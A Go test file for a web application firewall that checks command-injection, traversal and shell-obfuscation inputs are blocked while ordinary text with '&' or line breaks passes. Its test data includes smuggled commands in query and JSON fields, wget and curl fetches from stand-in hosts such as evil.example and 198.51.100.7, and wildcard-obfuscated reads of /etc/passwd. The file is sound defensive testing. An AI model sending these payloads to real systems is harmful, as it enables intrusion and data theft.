package waf

import (
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
)

// Command injection and traversal forms added in 0.20.0, and the normal
// requests that must stay allowed while catching them.
func TestCmdiAndTraversalForms(t *testing.T) {
	e := newTestEngine(t)
	query := func(v string) bool {
		return e.Inspect(httptest.NewRequest("GET", "/view?file="+v, nil), nil).Attack
	}
	body := func(b string) bool {
		r := httptest.NewRequest("POST", "/api/run", strings.NewReader(b))
		r.Header.Set("Content-Type", "application/json")
		return e.Inspect(r, []byte(b)).Attack
	}
	for _, v := range []string{"a.txt%26id", "x%26whoami", "x%26wget%20http://evil.example/x", "x%26cmd%20/c%20dir",
		"%uff0e%uff0e%255cetc%255cpasswd"} {
		if !query(v) {
			t.Errorf("query %q not blocked", v)
		}
	}
	for _, b := range []string{`{"file":"x\nid"}`, `{"file":"a.txt%0awget -qO- evil.example"}`, `{"host":"x\ncmd /c dir"}`,
		`{"host":"127.0.0.1\nsleep 5"}`, `{"f":"x\ncat /etc/hosts"}`} {
		if !body(b) {
			t.Errorf("body %s not blocked", b)
		}
	}
	// Must stay allowed: GraphQL lists fields one per line ("id"), and
	// ordinary text uses & and line breaks.
	for _, b := range []string{
		`{"query":"query Q {\n  user {\n    id\n    name\n  }\n}"}`,
		`{"message":"Tom & Jerry\nid card photo attached"}`,
		`{"note":"R&D meeting\nsleep well everyone"}`,
	} {
		if body(b) {
			t.Errorf("normal body %s blocked", b)
		}
	}
	for _, v := range []string{"Tom%26Jerry", "R%26D%20report", "salt%26pepper"} {
		if query(v) {
			t.Errorf("normal query %q blocked", v)
		}
	}
}

// Shell obfuscation (0.20.1): quotes and backslashes inside words, $IFS
// and < for spaces, wildcard paths, /bin/ prefixes.
func TestShellObfuscation(t *testing.T) {
	e := newTestEngine(t)
	query := func(v string) bool {
		return e.Inspect(httptest.NewRequest("GET", "/x?host="+url.QueryEscape(v), nil), nil).Attack
	}
	for _, v := range []string{"x;i''d", `a.png&wh''oami`, `x|who\ami`, `1;c''url$IFShttp://198.51.100.7/s.sh`,
		"a.png;;ca''t\t/???/???swd", "x|ta''il\t/???/?a???d", `"|/bin/ping$IFS-c$IFS4$IFS198.51.100.7`,
		"x\nn''slookup x.example.nip.io", "};;tai''l /?t?/?ass?d", `"$(tai''l	/et?/p??sw?)`, "|&sle''ep<10", "x`who''ami`"} {
		if !query(v) {
			t.Errorf("%q not blocked", v)
		}
	}
	for _, v := range []string{`it''s fine`, `don\'t stop`, "a<b and c>d", "salt & pepper; more info", "R&D | head office",
		"price; more details at /help", `path C:\new\id`, "tail of the story", "rock&roll"} {
		if query(v) {
			t.Errorf("normal %q blocked", v)
		}
	}
}
